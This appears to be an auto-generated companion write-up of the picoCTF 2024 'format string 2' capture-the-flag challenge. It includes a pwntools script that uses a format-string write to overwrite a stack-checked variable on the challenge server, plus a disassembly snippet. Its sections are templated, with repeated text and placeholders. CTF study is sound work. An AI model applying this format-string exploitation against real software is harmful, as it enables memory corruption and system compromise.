# format string 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7596E68FA7D82885`
> Repository: noamgariani11/picoCTF-2024-Writeup
> Original path: Binary Explotation/format-string-2.md
> Source: https://github.com/noamgariani11/picoCTF-2024-Writeup/blob/a693f833275eb3afb8d272c3304d3f130d3f65da/Binary%20Explotation/format-string-2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This program is not impressed by cheap parlor tricks like reading arbitrary data off the stack. To impress this program you must change data on the stack! Download the binary here. Download the source here. Connect with the challenge instance here: nc rhea.picoctf.net 64167

## Concept

This program is not impressed by cheap parlor tricks like reading arbitrary data off the stack. To impress this program you must change data on the stack! Download the binary here. Download the source here. Connect with the challenge instance here: nc rhea.picoctf.net 64167

## Objective

Reproduce the documented solution for format string 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

wget, netcat, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```text
from pwn import *

context.log_level = "critical"
context.binary = ELF('./vuln')

p = remote('rhea.picoctf.net', 64167)

def exec_fmt(payload):
    p = remote('rhea.picoctf.net', 64167)
    p.sendline(payload)
    return p.recvall()

autofmt = FmtStr(exec_fmt)
offset = autofmt.offset

payload = fmtstr_payload(offset, {0x404060: 0x67616c66})

p.sendline(payload)

flag = p.recvall()

print("Flag: ", flag)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
401273:	8b 05 e7 2d 00 00    	mov    0x2de7(%rip),%eax        # 404060 
  401279:	3d 66 6c 61 67       	cmp    $0x67616c66,%eax

## Source

- Repository: `noamgariani11/picoCTF-2024-Writeup`
- Path: `Binary Explotation/format-string-2.md`
- Commit: `a693f833275eb3afb8d272c3304d3f130d3f65da`
- URL: https://github.com/noamgariani11/picoCTF-2024-Writeup/blob/a693f833275eb3afb8d272c3304d3f130d3f65da/Binary%20Explotation/format-string-2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
